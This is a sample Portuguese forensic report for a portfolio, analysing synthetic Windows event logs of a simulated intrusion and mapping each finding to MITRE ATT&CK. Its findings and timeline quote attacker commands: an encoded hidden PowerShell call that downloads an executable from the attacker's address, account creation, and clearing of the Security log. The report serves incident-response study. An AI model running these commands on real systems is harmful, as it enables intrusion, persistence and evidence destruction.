# Laudo técnico: exame de registros de eventos do Windows

> **Documento de exemplo, para portfólio.** Os registros examinados foram gerados artificialmente por `gerar_cenario.py`. Nomes, endereços IP e contas são fictícios. Este documento não tem valor pericial.

## 1. Identificação

- **Caso:** Exemplo: incidente na estação WS-FIN-07
- **Examinador:** (exemplo)
- **Data da análise:** 11/12/2026 14:07:20 (-03:00) / 17:07:20 UTC
- **Ferramenta:** triagem 1.0.0 (Linux 6.18.44-fc-v1523 / Python 3.13.18)

## 2. Objetivo e quesitos

Examinar os registros de eventos fornecidos e responder aos quesitos abaixo.

1. Os registros indicam acesso não autorizado ao equipamento examinado?
2. Em caso positivo, quando, a partir de qual endereço e com qual conta?
3. Que ações foram executadas após o acesso?
4. Há indícios de persistência (meios de voltar ao equipamento) ou de remoção de vestígios?

## 3. Material examinado

| Arquivo | Tamanho (bytes) | SHA-256 na entrada | Conferência no fim |
|---|---:|---|---|
| Security.xml | 68535 | `542e82d0f899db21afdb49dc5652edb59667bc0b5913699d850824fc62106ff8` | íntegro (hash igual) |
| System.xml | 1930 | `cb931e7993ad444fa36550ec39f9bf86fbd58ac3528473e857eeeaa97fd1c014` | íntegro (hash igual) |

O hash SHA-256 de cada arquivo foi calculado antes da leitura e conferido de novo ao fim da análise, conforme registrado em `custodia.json`. Os arquivos foram abertos somente para leitura.

## 4. Metodologia

1. Registro do hash SHA-256 de cada arquivo (cadeia de custódia, CPP arts. 158-A a 158-F; ABNT NBR ISO/IEC 27037).
2. Leitura dos eventos em XML, normalização dos campos e ordenação cronológica.
3. Aplicação de 8 regras de detecção (R01 a R08), cada uma mapeada a técnicas do MITRE ATT&CK.
4. Montagem da linha do tempo e correlação dos achados por conta, endereço IP e horário.
5. Nova conferência do hash das evidências.

Os horários dos registros estão em UTC. Neste laudo eles aparecem também no fuso -03:00.

## 5. Exames

### 5.1 Visão geral

- **Eventos lidos:** 55
- **Período:** 20/11/2026 08:01:40 (-03:00) / 11:01:40 UTC até 20/11/2026 23:25:31 (-03:00) / 02:25:31 UTC
- **Equipamento(s):** WS-FIN-07.lab.local
- **Eventos por tipo:** Security/1102: 1, Security/4624: 2, Security/4625: 35, Security/4634: 2, Security/4672: 1, Security/4688: 9, Security/4720: 1, Security/4722: 1, Security/4732: 1, System/7045: 2

### 5.2 Achados

#### R07: Serviço instalado: PDFReaderUpdate

- **Severidade:** BAIXA
- **Quando:** 20/11/2026 12:20:44 (-03:00) / 15:20:44 UTC
- **MITRE ATT&CK:** T1543.003 Create or Modify System Process: Windows Service (Persistence)
- **Registros de referência:** System#9120

Serviço PDFReaderUpdate instalado (evento 7045) com o binário "C:\Program Files\PDFReader\updater.exe" /service, início demand start, executando como LocalSystem.

#### R01: Tentativas de força bruta a partir de 203.0.113.45

- **Severidade:** ALTA
- **Quando:** 20/11/2026 23:10:03 (-03:00) / 02:10:03 UTC
- **MITRE ATT&CK:** T1110.003 Brute Force: Password Spraying (Credential Access)
- **Registros de referência:** Security#48215, Security#48216, Security#48217, Security#48218, Security#48219, Security#48220 e mais 28

34 falhas de logon (evento 4625) vindas de 203.0.113.45 em 135 segundos, contra 5 conta(s): admin, administrador, backup, financeiro, suporte. Motivos: 19x senha incorreta, 15x usuário inexistente. O uso de várias contas aponta para password spraying.

#### R02: Logon bem-sucedido de 203.0.113.45 após as falhas

- **Severidade:** CRÍTICA
- **Quando:** 20/11/2026 23:12:32 (-03:00) / 02:12:32 UTC
- **MITRE ATT&CK:** T1078 Valid Accounts (Initial Access), T1133 External Remote Services (Initial Access)
- **Registros de referência:** Security#48249

A conta WS-FIN-07\suporte entrou com sucesso (evento 4624, logon tipo 10: remoto interativo (RDP)) a partir de 203.0.113.45, o mesmo endereço das tentativas de força bruta. Workstation informada: WIN-ATK01. LogonId: 0x5A3F21.

#### R03: Comandos de reconhecimento do sistema

- **Severidade:** MÉDIA
- **Quando:** 20/11/2026 23:16:30 (-03:00) / 02:16:30 UTC
- **MITRE ATT&CK:** T1033 System Owner/User Discovery (Discovery), T1087.001 Account Discovery: Local Account (Discovery), T1069.001 Permission Groups Discovery: Local Groups (Discovery), T1016 System Network Configuration Discovery (Discovery), T1082 System Information Discovery (Discovery)
- **Registros de referência:** Security#48252, Security#48253, Security#48254, Security#48255, Security#48256

5 comando(s) de reconhecimento executados pela(s) conta(s) suporte: whoami /all; net user; net localgroup administradores; ipconfig /all; systeminfo.

#### R04: PowerShell com comando codificado em Base64

- **Severidade:** CRÍTICA
- **Quando:** 20/11/2026 23:19:05 (-03:00) / 02:19:05 UTC
- **MITRE ATT&CK:** T1059.001 Command and Scripting Interpreter: PowerShell (Execution), T1027 Obfuscated Files or Information (Defense Evasion), T1105 Ingress Tool Transfer (Command and Control)
- **Registros de referência:** Security#48257

A conta suporte executou PowerShell com -EncodedCommand. Conteúdo decodificado: `Invoke-WebRequest -Uri http://203.0.113.45/u.exe -OutFile C:\ProgramData\u.exe`. O comando decodificado baixa um arquivo da internet.

#### R05: Conta local criada: svc_backup

- **Severidade:** ALTA
- **Quando:** 20/11/2026 23:20:10 (-03:00) / 02:20:10 UTC
- **MITRE ATT&CK:** T1136.001 Create Account: Local Account (Persistence)
- **Registros de referência:** Security#48258

A conta suporte criou a conta local svc_backup (evento 4720).

#### R06: Inclusão no grupo Administradores

- **Severidade:** ALTA
- **Quando:** 20/11/2026 23:20:30 (-03:00) / 02:20:30 UTC
- **MITRE ATT&CK:** T1098 Account Manipulation (Persistence)
- **Registros de referência:** Security#48260

A conta suporte adicionou S-1-5-21-3623811015-3361044348-30300820-1012 ao grupo local Administradores (evento 4732).

#### R07: Serviço instalado: WinUpdateSvc

- **Severidade:** ALTA
- **Quando:** 20/11/2026 23:22:40 (-03:00) / 02:22:40 UTC
- **MITRE ATT&CK:** T1543.003 Create or Modify System Process: Windows Service (Persistence)
- **Registros de referência:** System#9121

Serviço WinUpdateSvc instalado (evento 7045) com o binário C:\ProgramData\u.exe, início auto start, executando como LocalSystem. O binário está numa pasta onde qualquer usuário pode gravar, o que é incomum para serviço legítimo.

#### R08: Log Security apagado

- **Severidade:** ALTA
- **Quando:** 20/11/2026 23:24:55 (-03:00) / 02:24:55 UTC
- **MITRE ATT&CK:** T1070.001 Indicator Removal: Clear Windows Event Logs (Defense Evasion)
- **Registros de referência:** Security#48261

O log Security foi limpo pela conta suporte (evento 1102). Limpar o log é uma forma comum de apagar vestígios; se a coleta dependesse só do log local, os eventos anteriores teriam se perdido.

### 5.3 Linha do tempo dos fatos relevantes

| Horário (-03:00) | Evento | O que aconteceu | Regra |
|---|---|---|---|
| 20/11/2026 12:20:44 | 7045 | Serviço instalado: PDFReaderUpdate -> "C:\Program Files\PDFReader\updater.exe" /service | R07 |
| 20/11/2026 23:10:03 a 23:12:19 | 4625 (x34) | 34 falhas de logon vindas de 203.0.113.45 | R01 |
| 20/11/2026 23:12:32 | 4624 | Logon com sucesso de suporte (tipo 10: remoto interativo (RDP)) de 203.0.113.45 | R02 |
| 20/11/2026 23:16:30 | 4688 | suporte executou: whoami /all | R03 |
| 20/11/2026 23:16:41 | 4688 | suporte executou: net user | R03 |
| 20/11/2026 23:16:55 | 4688 | suporte executou: net localgroup administradores | R03 |
| 20/11/2026 23:17:20 | 4688 | suporte executou: ipconfig /all | R03 |
| 20/11/2026 23:17:48 | 4688 | suporte executou: systeminfo | R03 |
| 20/11/2026 23:19:05 | 4688 | suporte executou: powershell.exe -NoP -W Hidden -enc SQBuAHYAbwBrAGUALQBXAGUA… (ver achado) | R04 |
| 20/11/2026 23:20:10 | 4720 | suporte criou a conta svc_backup | R05 |
| 20/11/2026 23:20:30 | 4732 | suporte adicionou S-1-5-21-3623811015-3361044348-30300820-1012 ao grupo Administradores | R06 |
| 20/11/2026 23:22:40 | 7045 | Serviço instalado: WinUpdateSvc -> C:\ProgramData\u.exe | R07 |
| 20/11/2026 23:24:55 | 1102 | Log Security apagado por suporte | R08 |

A linha do tempo completa, com todos os eventos, está em `linha_do_tempo.csv`.

## 6. Respostas aos quesitos

**Quesito 1.** Os registros indicam acesso não autorizado ao equipamento examinado?

Sim. Os registros são compatíveis com acesso não autorizado: houve uma sequência de tentativas de senha a partir de um endereço externo, seguida de logon bem-sucedido a partir do mesmo endereço (achados R01 e R02).

**Quesito 2.** Em caso positivo, quando, a partir de qual endereço e com qual conta?

O logon ocorreu em 20/11/2026 23:12:32 (-03:00) / 02:12:32 UTC, a partir de 203.0.113.45, com a conta WS-FIN-07\suporte (logon tipo 10). Os registros identificam a conta usada, não a pessoa que a operava.

**Quesito 3.** Que ações foram executadas após o acesso?

Foram registradas as seguintes ações, em ordem cronológica:

   - 20/11/2026 23:16:30: Comandos de reconhecimento do sistema (R03).
   - 20/11/2026 23:19:05: PowerShell com comando codificado em Base64 (R04).
   - 20/11/2026 23:20:10: Conta local criada: svc_backup (R05).
   - 20/11/2026 23:20:30: Inclusão no grupo Administradores (R06).
   - 20/11/2026 23:22:40: Serviço instalado: WinUpdateSvc (R07).

**Quesito 4.** Há indícios de persistência (meios de voltar ao equipamento) ou de remoção de vestígios?

Sim. Há indícios de persistência (Conta local criada: svc_backup, R05; Inclusão no grupo Administradores, R06; Serviço instalado: WinUpdateSvc, R07), e de remoção de vestígios (Log Security apagado, R08).

## 7. Conclusão

Os registros examinados são compatíveis com uma intrusão, com tentativas de senha, acesso remoto bem-sucedido, reconhecimento do sistema, PowerShell ofuscado baixando um arquivo, criação de conta local, inclusão de conta em grupo administrativo, instalação de serviço com binário em pasta incomum e limpeza do log de eventos. Recomenda-se isolar o equipamento, preservar uma imagem do disco e da memória, desativar as contas envolvidas e bloquear o endereço de origem.

## 8. Limitações

- A análise se limita aos registros fornecidos. Eventos não auditados ou não coletados não aparecem.
- Registros de evento mostram a conta e o endereço de rede, não a identidade de quem operava o equipamento.
- Endereços IP podem pertencer a intermediários (VPN, proxy, equipamento já comprometido).
- As regras são heurísticas. Um achado indica algo a verificar, não prova por si só.

## Anexo A: mapa MITRE ATT&CK

| Tática | Técnica | Regras |
|---|---|---|
| Command and Control | T1105 Ingress Tool Transfer | R04 |
| Credential Access | T1110.003 Brute Force: Password Spraying | R01 |
| Defense Evasion | T1027 Obfuscated Files or Information | R04 |
| Defense Evasion | T1070.001 Indicator Removal: Clear Windows Event Logs | R08 |
| Discovery | T1016 System Network Configuration Discovery | R03 |
| Discovery | T1033 System Owner/User Discovery | R03 |
| Discovery | T1069.001 Permission Groups Discovery: Local Groups | R03 |
| Discovery | T1082 System Information Discovery | R03 |
| Discovery | T1087.001 Account Discovery: Local Account | R03 |
| Execution | T1059.001 Command and Scripting Interpreter: PowerShell | R04 |
| Initial Access | T1078 Valid Accounts | R02 |
| Initial Access | T1133 External Remote Services | R02 |
| Persistence | T1098 Account Manipulation | R06 |
| Persistence | T1136.001 Create Account: Local Account | R05 |
| Persistence | T1543.003 Create or Modify System Process: Windows Service | R07 |

---

Responsável pela análise: ______________________________
